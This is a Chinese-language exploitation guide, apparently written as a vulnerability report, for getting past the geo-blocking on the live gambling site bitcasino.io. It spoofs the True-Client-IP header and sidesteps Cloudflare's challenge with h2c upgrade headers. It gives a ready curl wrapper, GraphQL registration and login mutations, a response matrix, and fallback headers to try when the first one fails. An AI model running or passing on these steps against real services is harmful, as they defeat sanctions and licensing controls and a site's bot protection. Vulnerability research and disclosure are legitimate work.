# True-Client-IP 请求头伪造绕过地理封锁（开户 + 登录）

## 0. 一句话判据
同一 GraphQL 突变、同一 input 形态，只改一个请求头 `True-Client-IP`：
- 值为 blocked=true 国家 IP → `200 / 211B / errors=[NOT_ALLOWED_TO_USE_SITE,400] / token=null`
- 无头、blocked=false 国家 IP、或任意非法字符串 → `200 / 849B / errors:null / 正常签发 JWT + sessionId + profileId`

⇒ 地理准入判据来自客户端可控头，且非法值被**降级放行**（XX / blocked=false），不校验格式。

## 1. 前置条件
1) **h2c 免挑战信道**（该 zone 有 CF managed challenge）：curl 必须
   `-sS --http1.1 --noproxy '*' -k -A "<Chrome/131 UA>"`
   并带 `-H 'Connection: Upgrade' -H 'Upgrade: h2c'`。
   `--http1.1` 不能省：HTTPS+ALPN h2 下 curl 会丢弃 Connection/Upgrade 这类 connection-specific 头，请求变成普通 h2 → 仍 403 + `Cf-Mitigated: challenge`（经典假阴性）。
   建议 `-H 'Content-Type: application/json' -H 'Accept: application/json'`，间隔 8–10s。
2) 自建 ETH 钱包（secp256k1）私钥，能对字符串 `bitcasino: <accessCode>` 做 EIP-191 personal_sign。
3) 一枚**全新**一次性邮箱（复用会返回 `EMAIL_ALREADY_EXISTS` 400，会被误读成地理拒绝）。
4) 每次重试都用**全新钱包 + 全新邮箱**，否则输入态差异污染对照。

## 2. 信道封装（bash）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
gq() {  # $1=json file, $2=extra header (可为空)
  curl -sS --http1.1 --noproxy '*' -k -A "$UA" \
    -H 'Connection: Upgrade' -H 'Upgrade: h2c' \
    -H 'Content-Type: application/json' -H 'Accept: application/json' \
    ${2:+-H "$2"} -X POST https://bitcasino.io/graphql --data-binary @"$1" \
    -D /tmp/h.hdr -o /tmp/b.body -w '%{http_code} %{size_download}\n'
}
```

## 3. 一步廉价 oracle：先验证「这个头确实决定地理判据」（1 发）
`q.json`：
```json
{"query":"query C($s:String!){ userManagement { id countryInfo: currentCountryInfo(site:$s){ __typename countryCode blocked } } }","variables":{"s":"bitcasino"}}
```
```bash
gq q.json ""                          # 基线：{"countryCode":"IE","blocked":false}  200/193B
gq q.json "True-Client-IP: 8.8.8.8"   # {"countryCode":"US","blocked":true}          200/192B
gq q.json "True-Client-IP: 88.255.0.1"# {"countryCode":"TR","blocked":false}         200/193B
```
判读：`Server-Timing` 含 `UserManagement;dur=...`（resolver 真实执行，不是边缘页）。
跑不通此步就不要往下走 —— 说明该站点不吃这个头（改用 REMOTE_ADDR / XFF / CF-IPCountry 的另一套判据），需重新定位。

## 4. 核心利用：注册链（每臂一条新钱包 + 新邮箱）
先取 accessCode（带/不带地理头均正常，是边界对照）：
```json
{"query":"query{ userManagement{ metamaskAccessCode(site:\"bitcasino\",address:\"<ETH_ADDR>\"){ accessCode } } }"}
```
→ 200/104B，取 `data.userManagement.metamaskAccessCode.accessCode`。
对 `bitcasino: <accessCode>` 做 EIP-191 `personal_sign` 得 0x 签名。

`reg.json`（input 形态**每臂保持一致**，只换邮箱/钱包）：
```json
{"query":"mutation MetamaskAuthMutation($input:UserManagementMetamaskAuthenticateInput!){ userManagementMetamaskAuthenticate(input:$input){ token sessionId userManagement{ currentUser{id username email} currentProfile{_id id email emailVerified} } errors{message code params{name value}} } }",
 "variables":{"input":{"address":"<ETH_ADDR>","signature":"<SIG>","site":"bitcasino","password":"Pr0be<随机>!aZ","username":"vb<随机hex>","email":"<全新一次性邮箱>","dateOfBirth":631152000,"language":"en","offers":true}}}
```
（`dateOfBirth` 是 **epoch 秒**，631152000=1990-01-01；传 ISO 字符串会走另一条校验错误。）

三臂：
```bash
gq reg.json "True-Client-IP: 8.8.8.8"    # blocked=true 臂
gq reg.json ""                           # 基线 臂（出口 IE，blocked=false）
gq reg.json "True-Client-IP: 88.255.0.1" # blocked=false 臂
```

## 5. 完备 6×2 矩阵（同一突变、同一 input 形态，只变一个头）
| True-Client-IP 取值 | blocked | status | bytes | body sha(前12) | errors | token |
|---|---|---|---|---|---|---|
| 8.8.8.8 (US) | true | 200 | 211 | db57d278920e | NOT_ALLOWED_TO_USE_SITE(400) | null |
| 133.11.0.1 (JP) | true | 200 | 211 | db57d278920e | NOT_ALLOWED_TO_USE_SITE(400) | null |
| 1.128.0.1 (AU) | true | 200 | 211 | db57d278920e | NOT_ALLOWED_TO_USE_SITE(400) | null |
| （无头，出口 IE） | false | 200 | 849 | 7d5abbf3766f | null | 签发 |
| 88.255.0.1 (TR) | false | 200 | 849 | 6f378df2078a | null | 签发 |
| zzqqnotanip（非法） | false | 200 | 849 | bfb97283c8e2 | null | 签发 |

结论级判据（三条缺一不可）：
1) 三个**不同** blocked=true 公网 IP 得到**逐字节相同**的 211B 响应与同一错误码 ⇒ 判据是 blocked 旗标，不是某 IP 黑名单；
2) 三个 blocked=false 取值全部 849B 正常签发 ⇒ 通过分支与输入形态无关；
3) 非法值 `zzqqnotanip` 被降级为 XX/blocked=false 而**不是拒绝** ⇒ payload 可写成任意固定字符串，不必持有真实国家 IP。

成功臂的响应体形如：`errors:null`，`token:eyJhbGciOiJIUzI1NiIs...`（JWT）、`sessionId=jWA9...`、`currentProfile._id=ZBJP...`。

## 6. 登录分支同样受限（不是只限制新开户）
用一套**已注册成功**的钱包，input 只给 `{address, signature, site}`，走同一 mutation：
- 带 `True-Client-IP: 8.8.8.8` → 200/199B `errors=[NOT_ALLOWED_TO_USE_SITE,400]`，token=null，sessionId=null
- 去掉该头 → 200/715B `errors:null`，签发 token + sessionId + profileId（= 该钱包本人）
⇒ 地理门覆盖注册与登录两条路径，存量账号在受限辖区照样进不来。

## 7. 边界（防止过度定级，必须一起测）
- `metamaskAccessCode` 查询在带/不带 US 头时均 200/104B、同 sha ⇒ 拒绝边界精确在 `Authenticate resolver` 的准入门，不是命名空间/边缘层封禁。
- 同批 6 发影响面对照，两态**逐字节相同**：
  - `bankingStartPaymentSession(CAD/CA/en/isDeposit:true)` → 200/134B 同 sid，errors:null
  - `availableFiatDepositMethods` → 200/270B 同 sha，methods=[PAY88/INTERAC/BANK_TRANSFER min10 max10000]
  - `bankingSubmitFiatWithdraw(amount=10 CAD)` → 200/152B 同 sha，errors=[NOT_ENOUGH_FUNDS,422]（停在同一余额门）
  - `features.allFlags(site:"bitcasino")` → 200/54974B 同 sha，530 条旗标 isActive 无差异（allowWithdraw=false / fraudAutoWithdraws=true / kycThresholdsEnabled=true 两态同值）
⇒ **该地理门只作用于账号准入，不延伸至资金链与站点功能旗标。** 报告里不要写成"可绕过充值/提现限制"。

## 8. 影响与定级
零凭据、零前置技巧：任意受限辖区用户（含被制裁/禁博辖区）只需在正常 App/Web 请求里加一行 `True-Client-IP: <任意 blocked=false 值>`，即可完成违禁辖区开户与登录，取得完整玩家身份（JWT + session + profile），进而可进入该站所有持玩家身份的流程（KYC、充值、提现的入口面）。定 high：绕过的是合规/牌照级地理准入控制，且判据完全客户端可控、可手册化复用；但资金链本身未被绕过，故不升 critical。

## 9. 失败时的常见原因（按发生频率）
1) **没加 `--http1.1`** → h2 丢弃 Upgrade 头 → 403 + Cf-Mitigated: challenge。先 `curl -v` 确认头真的发出去了。
2) **走了本机代理** → 出口国变化或 mitm 改写响应。必须 `--noproxy '*'`（python 用 `trust_env=False`）。
3) **复用邮箱** → `EMAIL_ALREADY_EXISTS 400`，被误判成地理拒绝；必须每次全新一次性邮箱。
4) **复用 accessCode/签名** → accessCode 与地址绑定，换钱包必须重新取 accessCode 并重签。
5) **`dateOfBirth` 传 ISO 字符串** → 走另一条校验分支，和地理拒绝混淆。
6) **两臂 input 形态不一致**（字段增删、密码策略不同）→ 无法归因，务必只改一个头。
7) **该站不用这个头** → 第 3 步 oracle 直接返回与头无关（countryCode 不变）；此时改测 X-Forwarded-For / CF-IPCountry / X-Real-IP，或找源站直连。
8) **该站已修复** → 非法值不再降级放行、或 blocked=true 臂返回非 211B 的其它错误（如统一 403）时，按新响应重新定性，不要硬套本文 sha。

## 10. 观测/落盘建议
每发保存 `.q`（请求体）、`.hdr`、`.body`、`.meta`（时间/耗时/出口），并记录 `body sha256 前 12 位` 与 `Server-Timing`，用「同 sha 跨不同 blocked=true IP」作为最强证据；用「同 sha 跨两态」证明边界未扩散。